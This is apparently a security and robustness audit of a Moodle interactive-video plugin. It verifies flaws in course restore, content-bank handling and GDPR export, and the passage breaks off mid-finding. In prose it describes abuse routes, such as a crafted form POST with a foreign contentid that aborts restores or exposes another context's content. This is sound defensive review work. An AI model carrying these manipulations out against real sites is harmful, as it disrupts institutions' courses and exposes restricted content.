Refuted part — the stated trigger. "Common after a course restore without user data" is incorrect: the video is *activity* content, not user data. `backup/moodle2/backup_interactivevideo_stepslib.php:147` annotates `mod_interactivevideo/video` on the `$interactivevideo` element (outside the userinfo-gated branch that carries the `log` annotations at lines 138-141), and `restore_interactivevideo_stepslib.php:262` restores it with `add_related_files('mod_interactivevideo', 'video', null)`. A restore without user data keeps the video. The empty-area state is instead reachable via: a backup taken with the site-level "include files" setting off; a restore where the file is missing from/unreadable in the archive (Moodle logs and skips); or files removed at the storage/DB level. I also checked the paths that *cannot* produce it, which is why I did not raise severity: `mod_form.php:545-550` rejects `source == 'file'` with an empty `video` field, so the create/update form cannot save a file-sourced instance with no upload; the "delete video" button (`amd/src/mod_form.js:659-694`) is purely client-side (it clears `#id_video`, which then trips that same validation); and `interactivevideo_update_instance` (`lib.php:309-320`) only empties the area when it also flips `source` to `'url'`, which routes interactions.php down the `videourl` branch at line 100-101. One further nuance that narrows it: `get_area_files()` defaults `$includedirs = true`, so an area still holding its `.` directory record returns a non-empty array and `reset()` yields the directory record rather than `false` — no fatal, just a nonsense pluginfile URL. The true fatal needs an area with zero records, which the restore/storage paths above do produce (`delete_area_files()` removes the directory record too).

Fix is a two-line port of the `view.php:299-318` guard into interactions.php.

</details>

---

### process_completiondata() fatals on a completed item that has no matching completiondetails entry, aborting the whole restore

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_stepslib.php:159`  
**Verdict:** CONFIRMED

For each id in completeditems the code filters completiondetails for the entry with that id, then does $cdetails = reset($cdetails); $cdetails = json_decode($cdetails); $cdetails->id = $newitemid; (lines 159-161). When the filter matches nothing, reset() returns false, json_decode(false) is json_decode('') which returns null, and assigning ->id on null is a fatal Error on PHP 8 (on PHP 7.4, still in the CI matrix, it silently auto-vivifies a bare {"id":N} object instead, so the two halves of the matrix diverge). The filter callback at line 154-157 also dereferences json_decode($cdetails)->id with no null guard, so a single undecodable detail entry warns there and then fatals below. Line 145/149 have the same shape for a NULL completeditems column (the field is NOTNULL="false" in db/install.xml and rows predating the '[]' default carry NULL, giving foreach() on null). The mismatch is manufactured by the plugin's own current code: save_progress() at locallib.php:637-642 drops any completiondetails entry that fails is_object($item) && isset($item->id), while the completeditems rewrite at locallib.php:625-631 only removes the toggled id — so one malformed legacy detail entry is permanently discarded while its id stays in completeditems. Nothing else re-syncs the two columns. Because the failure is a fatal inside a restore step, the entire course restore/copy dies, not just this activity.

**How it fails:** A teacher backs up a course with 'include user data' and restores it (or a manager runs a course copy). One learner's interactivevideo_completion row lists item 4711 in completeditems but has no entry with id 4711 in completiondetails, because an earlier malformed detail was filtered out by save_progress(). On PHP 8 the restore step throws 'Attempt to assign property "id" on null' and the whole restore aborts partway through; on PHP 7.4 it completes but writes a detail object containing only an id, silently zeroing that interaction's XP for that learner.

<details><summary>Verification</summary>

The code is exactly as described. /Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_stepslib.php:149-163:

    foreach ($oldcompletionitems as $olditemid) {
        $newitemid = $this->get_mappingid('annotationitems', $olditemid);
        if ($newitemid) {
            $cdetails = array_filter($oldcompletiondetails, function ($cdetails) use ($olditemid) {
                $cdetails = json_decode($cdetails);
                return $cdetails->id == $olditemid;          // line 157
            });
            $cdetails = reset($cdetails);                    // line 159 -> false when no match
            $cdetails = json_decode($cdetails);              // line 160 -> json_decode("") === null
            $cdetails->id = $newitemid;                      // line 161 -> Error on PHP 8

PHP semantics hold: reset([]) is false; false coerces to "" for json_decode's string parameter (no deprecation, bool->string is a legal coercion); json_decode("") returns null; assigning a property on null is a fatal Error since PHP 8.0 ("Attempt to assign property \"id\" on null"). On PHP 7.4 it auto-vivifies with only a warning, and PHP 7.4 really is in this repo's matrix (.github/workflows/gha.yml:39-40, MOODLE_401_STABLE), so the divergence claim is accurate too. Nothing catches it: restore steps run under Moodle's default exception handler, so the restore/copy dies mid-way, not just this activity.

The real question is whether the precondition — an id in completeditems with no completiondetails entry carrying that id — is reachable. It is, but not primarily for the reason the candidate gives:

1. The stated cause is weak. Current save_progress (locallib.php:581-583) rejects any payload that is not an object with a numeric id BEFORE storing, so today's code cannot create a malformed detail entry; the is_object/isset filter at locallib.php:637-642 can only drop entries that were already malformed in the database. So current code propagates the mismatch, it does not manufacture it from clean data.

2. The strong cause is the pre-fix lost-update race this fork itself fixed. Upstream save_progress (git show 6afcbf9^:locallib.php) does `$record->completeditems = $completeditems;` — the client's whole snapshot — while merging only its own single detail into the read-modify-write of completiondetails, with no lock and no transaction. Two overlapping completions produce exactly the mismatch: request B, reading before A commits, writes completeditems ["12","15"] with details [d15], permanently losing d12 while "12" survives in completeditems. That is benign, ordinary use on every unfixed installation, and on this fork's own rows created before PR #3. The repo's own artefacts corroborate the state existing: classes/completion_reconciler.php:280-300 repairs items that lack a detail, cli/reconcile_completion.php exists solely for this, and the player tolerates the state client-side (amd/src/viewannotation.js:478-487, "earned = 0" when no detail is found). The reconciler is CLI-only — there is no db/tasks.php in the plugin — so such rows are never repaired automatically, and it only repairs items that left a log row (hasDetails interactions), so non-logging interactions stay mismatched forever.

3. The id must also map, so only a genuine item id of the same activity triggers it — a fabricated id makes get_mappingid() return false and the iteration is skipped. The race above produces genuine ids, so this is satisfied.

Two sub-claims are overstated. A NULL/'' completeditems at lines 145/149 gives foreach() on null, which is an E_WARNING in PHP 8, not a fatal — Moodle's default_error_handler does not throw for warnings. The sibling case is the fatal one: non-empty completeditems with NULL or '' completiondetails makes array_filter(null, ...) at line 154 a TypeError. Likewise the filter callback at line 157 dereferencing json_decode(...)->id only warns on an undecodable entry and evaluates null == <id> as false, so it excludes the entry rather than fatalling — the fatal is downstream at 161, as claimed.

No privilege boundary is crossed: the actor is a teacher with backup/restore (or a manager doing a course copy) with "include user data" selected, acting on legacy data. A student on an unfixed site could deliberately poison their own row to land a delayed restore denial, but on the current fork completeditems is server-merged from validated ids (locallib.php:588-631), so that route is already closed and only historical rows remain. Availability/robustness on one admin operation, data-dependent, no security impact and no data loss beyond the aborted restore — medium overstates it; low is the calibrated level. Fix is a guard: skip (or synthesise a minimal detail for) an item whose filter yields nothing, and coerce a non-array $oldcompletiondetails/$oldcompletionitems to [] before line 149/154.

</details>

---

### Restore leaves contentid pointing at the source site's content bank when the source contentbank_content row is missing

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_stepslib.php:107`  
**Verdict:** PARTIALLY-CONFIRMED

process_annotationitems() re-derives courseid, cmid, annotationid and contextid correctly (lines 81-84), and annotationid correctly uses get_new_parentid('interactivevideo'), i.e. the instance mapping, matching the column's real meaning. contentid is the exception. The create branch is gated on isset($data->cbname) — cbname comes from the LEFT JOIN against contentbank_content in backup_interactivevideo_stepslib.php:91, so it is null whenever the content bank row was deleted after the interaction was authored. There is no else: $data->contentid falls through to the insert at line 129 verbatim, carrying an id from the source installation's contentbank_content sequence. ivplugin_contentbank\main::get_contentbank_content() (plugins/contentbank/classes/main.php:135-145) resolves that id with $cb->get_content_from_id($id) and renders it, without checking that the content's own contextid belongs to the course the interaction now lives in. The correct handling is to null contentid (and disable the interaction) when the source content cannot be reconstructed.

**How it fails:** A teacher on site A deletes an H5P item from the course content bank but leaves the interaction in place, then exports the course. An administrator restores that .mbz on site B. Item 812 no longer exists on A, so cbname is null and contentid 812 is written unchanged. On site B content 812 exists and belongs to an unrelated course, so every learner opening the restored interaction is served that other course's content bank item.

<details><summary>Verification</summary>

CODE PATH: CONFIRMED. backup_interactivevideo_stepslib.php:86-97 LEFT JOINs {contentbank_content}, so cc.name (aliased cbname) is NULL when the source row was deleted. Moodle round-trips that as a true null, not '': backup/moodle2/backup_xml_transformer.class.php:77-78 encodes null as '$@NULL@$' and backup/util/helper/restore_structure_parser_processor.class.php:52-53 decodes it back to null, so isset($data->cbname) is false. restore_interactivevideo_stepslib.php:107 therefore fails, there is no else branch, and $data->contentid reaches the insert at line 129 unchanged — an id from the source installation's contentbank_content sequence. The candidate's read of the surrounding lines is also correct: annotationid uses get_new_parentid('interactivevideo') (line 83), which matches the column's real meaning (instance id, not course_modules.id), so the cmid trap does not invalidate anything here.

NO VALIDATION DOWNSTREAM: CONFIRMED. plugins/contentbank/classes/main.php:137-148 (get_contentbank_content) calls $cb->get_content_from_id($id) — core's contentbank.php:364-369 is a bare MUST_EXIST fetch — and never compares the content's contextid to the interaction's course. lib.php:1302-1343 (interactivevideo_output_fragment_getcontent) rebuilds $arg from the row, so contentid comes from the restored row and is passed straight through on the learner path.

FAILURE SCENARIO: REFUTED AS WRITTEN. "Every learner opening the restored interaction is served that other course's content bank item" does not hold. contenttype_h5p::get_view_content (contentbank/contenttype/h5p/classes/contenttype.php:65-69) returns only \core_h5p\player::display(...), i.e. an iframe to /h5p/embed.php (h5p/classes/player.php:165-190); the base contenttype::get_view_content (contentbank/classes/contenttype.php:240-245) returns ''. Nothing of the foreign content is emitted server-side. The iframe request runs in the viewing user's session and core_h5p\api::can_access_pluginfile_hash (h5p/classes/api.php:566-572) applies require_course_login($course) for CONTEXT_COURSE files — content bank files live in the owning course's context — so a learner not enrolled in that other course gets the enrol/login screen, not the content. Core prevents the cross-course read for exactly the population the scenario names.

ESCALATION ROUTES ALSO CLOSED: plugins/contentbank/classes/helper.php:117-166 builds the picker and the edit link from the destination course's own search_contents(), so no teacher-facing handle on the foreign item; main::copy() line 206 gates on $contenttype->can_copy($content), which core evaluates against the content's own context, so a later course copy cannot pull the foreign item across either.

WHAT REMAINS: a real integrity defect — a restored interaction bound to an arbitrary contentbank_content id. Outcomes are (a) the id does not exist on the destination and get_content_from_id throws MUST_EXIST, breaking the interaction (it was already broken at the source, since the row was deleted there too), or (b) the id exists and, for a user who can reach both courses, the wrong item is embedded, plus a spurious contentbank_content_viewed event is triggered against another course's content on every server-side render (contentbank/classes/contenttype.php:241-243). No privilege boundary is crossed for anyone else. The proposed fix (null contentid and disable the interaction when the source content cannot be reconstructed, at restore_interactivevideo_stepslib.php:107) is still correct, and a contextid check inside get_contentbank_content would close the wrong-item rendering; severity belongs at low, not medium.

</details>

---

### Content bank author ids are written as 0 when the backup excludes user data

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_stepslib.php:109`  
**Verdict:** PARTIALLY-CONFIRMED

$cbdata->usercreated = $this->get_mappingid('user', $data->cbusercreated) and the usermodified line below it. backup_final_task.class.php:79 only writes users.xml when the root 'users' setting is on, so a template-style backup taken without user data has no user mappings at all; get_mappingid() returns false and both fields land as 0 on a NOT NULL column with no matching user row. Core's convention for this is to fall back to $this->task->get_userid() (the restoring user).

**How it fails:** An administrator backs up a template course without user data and restores it into a new course. The H5P items are recreated in the target content bank with usercreated = 0, so the content bank listing renders an empty/unknown author for them and any code doing fullname() on that id gets a missing-record warning.

<details><summary>Verification</summary>

The code defect is real; the candidate's trigger and consequence are both partly wrong.

What is confirmed:
- /Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_stepslib.php:109-110 assigns `$cbdata->usercreated = $this->get_mappingid('user', $data->cbusercreated)` and the same for `usermodified`, then inserts at :118 with no fallback. `restore_structure_step::get_mappingid()` defaults `$ifnotfound = false`, and pgsql_native_moodle_database::normalise_value (moodle-501/public/lib/dml/pgsql_native_moodle_database.php:772) casts `false` to `0`, so the row lands with `usercreated = 0` on a NOT NULL column whose XMLDB key is a foreign key to `user` (lib/db/install.xml:4485, 4494 — not enforced at DB level, so no error, just an orphan).
- The precondition is real: `backup_final_task.class.php:79` only adds `backup_users_structure_step` when the `users` root setting (or kept roles) is on, so a no-user-data backup carries no users.xml and therefore no `user` mappings, even though the plugin annotates `cbusercreated`/`cbusermodified` in backup_interactivevideo_stepslib.php:99-100.
- The candidate's claimed core convention is exactly right, and it is the strongest evidence this is a genuine divergence: core's own restore_contentbankcontent_structure_step (moodle-501/public/backup/moodle2/restore_stepslib.php:4410-4430) does the same `get_mappingid('user', ...)` and then explicitly handles the miss — comment "Users cannot always be mapped, e.g. when copying" — keeping the original id when `is_samesite()` and falling back to `$this->task->get_userid()` otherwise. The plugin's insert is a hand-rolled copy of that core step with the fallback dropped.

What is wrong in the candidate:
1. The stated scenario (full course backup without user data, restored into a new course) does NOT reach the buggy line. `contentbankcontent` is a root setting defaulting to on (backup_root_task.class.php:185; admin default backup/backup_import_contentbankcontent), so restore_course_task.class.php:143-144 runs core's contentbank restore, whose after_execute calls `add_related_files('contentbank', 'public', 'contentbank_content')` — the course task runs before activity tasks, so by the time process_annotationitems runs, the `files` lookup at restore_interactivevideo_stepslib.php:87-98 finds the restored contenthash in the target course context and takes the `$data->contentid = $file->itemid` branch, never reaching :107. The paths that do reach it are: (a) an activity-level backup restored into a different course (no contentbank.xml in the archive at all — this is the branch's raison d'etre), (b) any restore/import with the content-bank setting unchecked, (c) a cross-site restore where the annotated users cannot be mapped (restorer lacking moodle/restore:createuser). Combined with `users` off, these are ordinary teacher workflows, so the finding survives — but not via the route described.
2. The claimed consequence "any code doing fullname() on that id gets a missing-record warning" is false. `\core_user::get_user(0)` returns false (IGNORE_MISSING) and `fullname(false)` returns '' at its `if (empty($user))` guard (moodle-501/public/lib/moodlelib.php:3183). The observable effect is a blank Author column in the content bank listing (contentbank/classes/output/bankcontent.php:102,113), plus the content never matching the `$USER->id == usercreated` ownership checks (contentbank/classes/content.php:402, contenttype.php:351/386/487) and being invisible to core_contentbank's privacy export for its real author (contentbank/classes/privacy/provider.php:100,181). No warning, no privilege change — nobody authenticates as id 0 in the content bank, which requires login.

Severity stays low: data-integrity/attribution defect on an authoring path, no boundary crossed. Fix is a two-line mirror of core: on a falsy mapping, use `$data->cbusercreated` when `$this->task->is_samesite()`, else `$this->task->get_userid()`.

</details>

---

### A content bank item stored outside the course context aborts the restore with unknown_context_mapping

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_stepslib.php:124`  
**Verdict:** CONFIRMED

add_related_files('contentbank', 'public', 'cbcontent', $data->cbcontextid) passes the backup's stored cbcontextid as $filesctxid. restore_dbops::send_files_to_pool() (restore_dbops.class.php:977-981) looks that old context up in the 'context' mapping and throws restore_dbops_exception('unknown_context_mapping') when it is absent. Only three contexts are mapped: old course -> new course, old system -> new system (restore_stepslib.php:47-53) and the module contexts. A coursecat-level content bank context is not among them, so the restore dies rather than degrading. The backup side has the matching blind spot: backup_interactivevideo_stepslib.php:150 annotates contentbank files at context_course::instance($this->task->get_courseid()) only, so content held at category or system level is never captured in the first place and would restore as an empty content bank entry even if the mapping existed. Today the picker in ivplugin_contentbank/classes/helper.php:118 only lists search_contents('', $coursecontext->id), so this is latent rather than live — but interactivevideo_items.contentid is a plain hidden PARAM_INT field on the form (plugins/contentbank/classes/form.php:68) with no check that the chosen content belongs to the course, so a crafted submission reaches it, and so would any future picker that offers the category bank.

**How it fails:** An author POSTs the interaction form with contentid set to a content bank item held in the category-level bank (the field is an unvalidated hidden PARAM_INT). The course later gets backed up and restored or copied; process_annotationitems reaches line 124 with a coursecat context id, send_files_to_pool finds no context mapping, and the entire course restore aborts with unknown_context_mapping.

<details><summary>Verification</summary>

Every link in the chain checks out, and the trigger is in fact easier to reach than the candidate claimed.

**1. The throw is real and unconditional on the mapping lookup.**
`/Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/restore_interactivevideo_stepslib.php:124` calls `$this->add_related_files('contentbank', 'public', 'cbcontent', $data->cbcontextid)`. Core's `restore_structure_step::add_related_files()` (`moodle-502/public/backup/util/plan/restore_structure_step.class.php:225-239`) passes that 4th argument straight through as `$oldcontextid` to `restore_dbops::send_files_to_pool()`. There, at `moodle-502/public/backup/util/dbops/restore_dbops.class.php:976-982`:

```php
$newcontextrecord = self::get_backup_ids_record($restoreid, 'context', $oldcontextid);
if (!$newcontextrecord || !$newcontextrecord->newitemid) {
    throw new restore_dbops_exception('unknown_context_mapping', $oldcontextid);
}
```

Critically this fires **before** the `backup_files_temp` query, so "no files were backed up for that context" does not degrade to a no-op — it aborts. Nothing in the restore step or plan catches `restore_dbops_exception`, so the whole course restore dies.

**2. The context set really is that narrow.** Only four kinds of context are ever mapped: old course → new course and old system → new system (`restore_stepslib.php:47-53`), module contexts (`restore_stepslib.php:5059`), and block contexts (`restore_stepslib.php:4586`, `:4607`, `:4651`). A `coursecat` context is mapped nowhere — grep confirms zero hits. A *different course's* context is likewise unmapped.

**3. The write side is unvalidated, as claimed.** `plugins/contentbank/classes/form.php:68-69` declares `contentid` as a bare hidden `PARAM_INT`; `validation()` at `:331-337` only rejects empty. The server-side gate in `plugins/contentbank/classes/main.php:294` is `!$DB->record_exists('contentbank_content', ['id' => $data->contentid])` — existence only, **no context check**. The picker at `plugins/contentbank/classes/helper.php:118` (`$cb->search_contents('', $coursecontext->id)`) scopes only the UI. So a crafted POST storing a category-level `contentid` reaches the database exactly as described.

**4. There is a stronger, non-crafted path the candidate missed — this is the reason I would not downgrade it to theoretical.** `plugins/contentbank/classes/main.php:191-257` is the cross-course import/paste copy. `locallib.php:1523` inserts the item row into the destination course *with the source `contentid` intact*, then calls `copy()` at `:1531`. Inside `copy()`, if `can_copy()` returns false (`main.php:240-247`) or a `moodle_exception` is thrown (`:248-255`), `$annotation->contentid` is never reassigned and `$DB->update_record` at `:229` never runs — the already-inserted destination row keeps pointing at the **source course's** content bank item. `can_copy()` (`moodle-502/public/contentbank/classes/contenttype.php:471-491`) evaluates `moodle/contentbank:copyanycontent`/`copycontent` against the *source content's* context, so an ordinary teacher importing an interaction authored by someone else trips it routinely. The `$warnings[]` collected at `:234/:242/:250` is a dead local — never returned, never shown — so the user gets no signal. Back up that destination course and restore it into a third course and `cbcontextid` is course A's context: unmapped, `unknown_context_mapping`, restore aborts.

**5. The guards do not save it.** The early exit at `restore_...stepslib.php:107` (`$oldcourseid != $this->get_courseid() || !$this->task->is_samesite()`) is satisfied by any restore into a different course, which is exactly the scenario. The contenthash short-circuit at `:89-98` looks only in the *target* course context and will not match. Deleted content is safe (`LEFT JOIN` yields null `cbname`, and `isset(null)` is false, `:107`), so that variant does not throw.

**6. The backup-side blind spot is also confirmed.** `backup_interactivevideo_stepslib.php:150` annotates contentbank files at `context_course::instance($this->task->get_courseid())->id` only (`backup_nested_element::annotate_files($component, $filearea, $elementname, $filesctxid)`), so out-of-course content is never captured. For a *system*-level `cbcontextid` the mapping exists, so there is no abort — instead the restore silently produces an empty content bank entry. Two distinct outcomes: abort for coursecat/foreign-course, silent content loss for system.

The cmid-means-instance-id trap is not load-bearing here — the annotation keys on `contentid` and the failure is driven by `cbcontextid`, both of which are genuine content bank values from `contentbank_content`.

Severity stays **low**: no confidentiality or privilege boundary is crossed. The impact is availability/robustness — a poisoned item makes every future backup/restore or course-copy of that course fail with an opaque `unknown_context_mapping`, which an admin can only diagnose by hunting the offending `interactivevideo_items.contentid` by hand. The fix is two-part: validate on write that the chosen content bank item belongs to the course context, and on restore guard line 124 with a `get_mappingid('context', $data->cbcontextid)` check so an unmapped context degrades instead of aborting.

</details>

---

### export_user_data exports the log's file references but never the files themselves, and never rewrites @@PLUGINFILE@@ URLs

**Where:** `classes/privacy/provider.php:243`  
**Verdict:** CONFIRMED

The export writes 'attachments' (line 243) and text1/text2/text3 (lines 250-252) as raw column values into the JSON, but never calls writer::export_area_files for the 'attachments', 'text1', 'text2' or 'text3' areas of the module context with the log id as itemid. The only file export is helper::export_context_files at line 178, which for a module context exports the activity's intro area only (moodle-501/public/privacy/classes/local/request/helper.php:143-149 dispatching to export_context_module_files).

The text columns are also exported verbatim, without writer::with_context(...)->rewrite_pluginfile_urls, so embedded images arrive in the export as literal @@PLUGINFILE@@ tokens pointing at files that are not in the archive. Contrast the completion/log deletion paths and the backup step (backup_interactivevideo_stepslib.php:138-141), which both know these areas belong to the log row.

Result: a subject access request returns an incomplete copy of the data. The user's own uploaded files — the most substantive personal data the activity holds — are absent, and the integer in 'attachments' is meaningless to the recipient.

**How it fails:** A student who submitted an ivform interaction with a file upload and an inline image requests a copy of their data. The export contains an interactivevideo_log entry whose text1 field is a JSON blob with '@@PLUGINFILE@@/answer.pdf' and whose attachments field is an integer, and the archive contains no files/ directory for the activity beyond the intro. The student receives an export that omits the documents they submitted.

<details><summary>Verification</summary>

Verified end to end; the candidate's factual claims all hold, but it is a privacy/compliance completeness defect with no attacker and no privilege boundary crossed, so I downgrade medium -> low.

1. The files exist and are keyed on the log id. `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:448-457` declares the module's file areas as public, content, endscreentext, attachments, text1, text2, text3. `/Users/uaiblaine/dev/moodle-mod_interactivevideo/backup/moodle2/backup_interactivevideo_stepslib.php:138-141` annotates exactly `attachments`, `text1`, `text2`, `text3` with itemid `'id'` on the `interactivevideo_log` element, i.e. component `mod_interactivevideo`, itemid = log row id. The plugin's own cleanup agrees: `/Users/uaiblaine/dev/moodle-mod_interactivevideo/locallib.php:1626-1630` (and 1678, 2044, and `ajax.php:163`) call `$fs->delete_area_files($contextid, 'mod_interactivevideo', 'attachments'|'text1'|'text2'|'text3', $log->id)`.

2. Student uploads really land there. `/Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:1009-1067` copies each filemanager field's draft files into a new draft area and records each as `@@PLUGINFILE@@/field-N_<filename>` inside the JSON; editor fields get the same treatment at 1069-1091; then line 1094-1100 does `file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent, 'text1', $data['id'])` where `$data['id']` is the `interactivevideo_log` row id and `$filecomponent` is `mod_interactivevideo`. Line 1102 then stores that JSON verbatim into `text1`. So both the uploaded documents and the inline images live in the `text1` area at itemid = log id, and the DB column holds only `@@PLUGINFILE@@` tokens.

3. The export omits them. `/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/privacy/provider.php:238-253` writes `attachments` and `text1`-`text3` as raw column values. The only file call in the whole provider is `helper::export_context_files($context, $user)` at line 178, and core dispatches that to `export_context_module_files()`, which exports one area only: `/Users/uaiblaine/dev/moodle-501/public/privacy/classes/local/request/helper.php:262-271` -> `->export_area_files([], $component, 'intro', 0)`. Grep over the whole repo (excluding `.claude/worktrees`) finds zero occurrences of `export_area_files` and zero of `writer::...rewrite_pluginfile_urls`; the five `file_rewrite_pluginfile_urls` hits are all display paths (`view.php:253`, `lib.php:597`, `locallib.php:1333`, `classes/main.php:64`, `plugins/richtext/classes/main.php:192`). The subplugin providers are `null_provider` (e.g. `plugins/richtext/classes/privacy/provider.php:28`), so nothing else picks the files up. The failure scenario therefore holds exactly as written.

Adversarial checks that did not refute it: the cmid trap is irrelevant here — the provider's joins are already the instance-id form (`ivl.cmid = iv.id`, provider.php:226) and the file itemid is the log id, not any cmid; core does not auto-export a context's files; and no other component covers `mod_interactivevideo`'s log areas.

Severity correction: this is reachable only through a legitimate subject access request run by an admin/DPO on behalf of the data subject. Nothing leaks, nothing escalates — the export is merely short. Real (Art. 15/20 non-compliance, and the recipient gets meaningless `@@PLUGINFILE@@` tokens plus a bare integer in `attachments`), but low.

Sibling worth its own entry, stronger than this one: the three deletion methods — `delete_data_for_all_users_in_context` (provider.php:297-306), `delete_data_for_users` (343-352) and `delete_data_for_user` (397-407) — delete the `interactivevideo_log` rows without any `delete_area_files` call, so an erasure request leaves the user's uploaded documents on disk as orphans. The plugin's own reset path at locallib.php:1623-1631 shows the author knows the four areas must be cleared per log id; the privacy provider is the one place that forgot. Data retained after an erasure request is a worse outcome than an incomplete export, and both come from the same omission.

</details>

---

### get_metadata omits seven columns of interactivevideo_log and lastviewed on interactivevideo_completion

**Where:** `classes/privacy/provider.php:58`  
**Verdict:** CONFIRMED

The interactivevideo_log declaration (lines 58-73) lists intg1-3, char1-3, text1-3, attachments, completionid, userid and the timestamps, but the table also has annotationid, intg4, intg5, intg6, char4, char5 and char6 (db/install.xml:104-118, added by db/upgrade.php:201-241). Those are in active use for learner-linked state — local_ivreaction filters comments by il.intg4 as the resolved flag (/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:561-563, written from amd/src/main.js:2309). The sibling plugin mod_flexbook, which mirrors this schema, does declare all of them (/Users/uaiblaine/dev/moodle-mod_flexbook/classes/privacy/provider.php:70-77), which makes this an omission rather than a deliberate scoping choice.

The interactivevideo_completion declaration (lines 47-56) likewise omits lastviewed (db/install.xml:88), the per-user playback position written at ajax.php:494 — behavioural data about where a named learner stopped watching.

Deletion is unaffected (whole rows are removed), so this is a disclosure/export completeness defect rather than a retention one: the privacy registry understates what is stored, and export_user_data (lines 196-253) does not return these values to the data subject either.

**How it fails:** A learner requests their data and reads the plugin privacy registry. Neither shows that the site records how far into each video they last watched (interactivevideo_completion.lastviewed) or the moderation state of their comments (interactivevideo_log.intg4); the export at lines 238-253 returns neither field, so the disclosed dataset is smaller than the stored one.

<details><summary>Verification</summary>

I tried to refute this on four fronts and it survived all of them.

**1. The omission is factually exact.**
`classes/privacy/provider.php:58-73` declares for `interactivevideo_log`: userid, timecreated, timemodified, completionid, attachments, intg1-3, char1-3, text1-3. `db/install.xml:104-118` shows the table also carries `annotationid`, `intg4`, `intg5`, `intg6`, `char4`, `char5`, `char6` — the six custom columns added by `db/upgrade.php:200-243` (savepoint 2025052803). None are declared.
`provider.php:47-56` declares `interactivevideo_completion` without `lastviewed`, which exists at `db/install.xml:88`.

**2. The columns really do hold learner-linked data (not dead schema).**
- `lastviewed` is written per-user at `ajax.php:494` in `update_watchedpoint`: `$DB->set_field('interactivevideo_completion', 'lastviewed', $watchedpoint, ['id' => $id])`, on a row keyed by `userid`. `amd/src/viewannotation.js:2086-2088` reads it back to resume playback. It is precisely "where this named learner stopped watching."
- `intg4` is the comment-resolved flag: `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:561-563` filters `il.intg4 = 1` / `il.intg4 != 1 OR il.intg4 IS NULL` for resolved/unresolved status, written from `amd/src/main.js:2309` (`field: 'intg4', // Resolved field`). It sits on an `interactivevideo_log` row that has a `userid`. `local_ivreaction` uses these six columns in 24 places, `local_ivquiz` in 6.

**3. The strongest refutation path — that another component declares them — fails.**
This was the one thing that could have made the site-level disclosure complete under a different frankenstyle name. It does not hold:
- `local_ivreaction` and `local_ivquiz` have **no privacy provider at all** (no `classes/privacy/` directory, no `core_privacy` reference anywhere in either repo).
- All five bundled subplugins (`plugins/{chapter,contentbank,iframe,richtext,skipsegment}/classes/privacy/provider.php`) implement `null_provider` — they declare zero data.
- `mod_interactivevideo`'s provider contains only the two `add_database_table` calls, no `add_subsystem_link` covering them.
The table belongs to `mod_interactivevideo`, so its provider is the sole authoritative declaration point, and it is silent on these columns.

**4. Core does not catch it, and neither does CI.** The core privacy compliance test validates interface implementation and the existence of lang strings for *declared* items; it never diffs declarations against `install.xml`. Confirming this: `lang/en/interactivevideo.php:368-382` has `privacy:metadata:intg1-3`, `char1-3`, `text1-3` and no `intg4-6`/`char4-6`/`lastviewed` strings — the gap is invisible to every existing gate.

**cmid trap — checked, and the candidate does not trip it.** The provider consistently joins `ivc.cmid = iv.id` / `ivl.cmid = iv.id` (provider.php:99, 110, 137, 145, 188, 226), correctly treating the column as the instance id, matching the corrected `install.xml` key comments. The candidate makes no cmid claim, so the trap does not undercut it.

**Failure scenario holds end to end.** Both fields named in the scenario are confirmed: the registry (get_metadata) never mentions them, and `export_user_data` omits them too — the completion export at lines 200-209 has no `lastviewed`, the log export at lines 238-253 has no `intg4-6`/`char4-6`. A subject access request returns strictly less than what is stored. Deletion is genuinely unaffected (lines 289, 305, 335, 351, 388, 406 delete whole rows by id), so the candidate's own framing as a disclosure defect rather than a retention one is correct and appropriately restrained.

**One scoping correction to the candidate's detail.** It cites `mod_flexbook` as proving the omission is accidental, and that comparison holds for the six custom columns and `lastviewed` — `/Users/uaiblaine/dev/moodle-mod_flexbook/classes/privacy/provider.php:56, 69-75` declares `lastviewed`, `intg4-6` and `char4-6`. But flexbook does **not** declare `annotationid` either (nor `cmid`), so the sibling argument does not support flagging `annotationid`; that column is a structural FK to the interaction item, conventionally omitted. The fix should cover `lastviewed`, `intg4-6` and `char4-6`; `annotationid` is defensible to leave out.

**Severity.** Correctly `low`. There is no attacker and no privilege boundary crossed — the actor is the data subject exercising an access request. It is a genuine GDPR Art.15 completeness defect with regulatory consequence for an installing institution, not an exploitable flaw. Fixing it requires adding the seven `privacy:metadata:*` strings to `lang/en/` and `lang/pt_br/` in lockstep, in alphabetic slots, per the fleet lang rule.

</details>

---

### Stored contentid is never proved to belong to the activity's course

**Where:** `plugins/contentbank/classes/form.php:331`  
**Verdict:** PARTIALLY-CONFIRMED

`contentid` is a hidden PARAM_INT field (form.php:68-69, fbform.php:57-58) and validation() only asserts it is non-empty (form.php:331-337, fbform.php:147-153). The picker built by helper::add_contentbank_elements lists only the course's own items, but nothing server-side re-checks the submitted value, so any id can be saved. At playback the hardened interactivevideo_output_fragment_getcontent rebuilds its arguments from the row (lib.php:1323) and calls main::get_content, which passes the stored `contentid` to get_contentbank_content — which, as above, resolves by id alone.

So the authoring form is a second, persistent route to the same cross-context read, and it survives fixing the getitem web service. It also outlives the author: the foreign item is then rendered to every learner who opens the interaction. validation() should confirm the content bank record's contextid is the course context the form was opened in (and main::get_contentbank_content should enforce the same invariant on the read side).

**How it fails:** An editing teacher in course A edits a contentbank interaction, intercepts the form POST and replaces contentid with the id of an item in the site-level content bank, then saves. Every student opening that interaction renders the site content bank item — the system-context embed passes core's H5P access check on login alone — publishing content the site administrator restricted to system content bank managers.

<details><summary>Verification</summary>

The mechanics of the candidate hold end to end; the claimed impact is overstated.

WHAT IS REAL (traced, file:line):

1. The value is attacker-controlled and unvalidated on save.
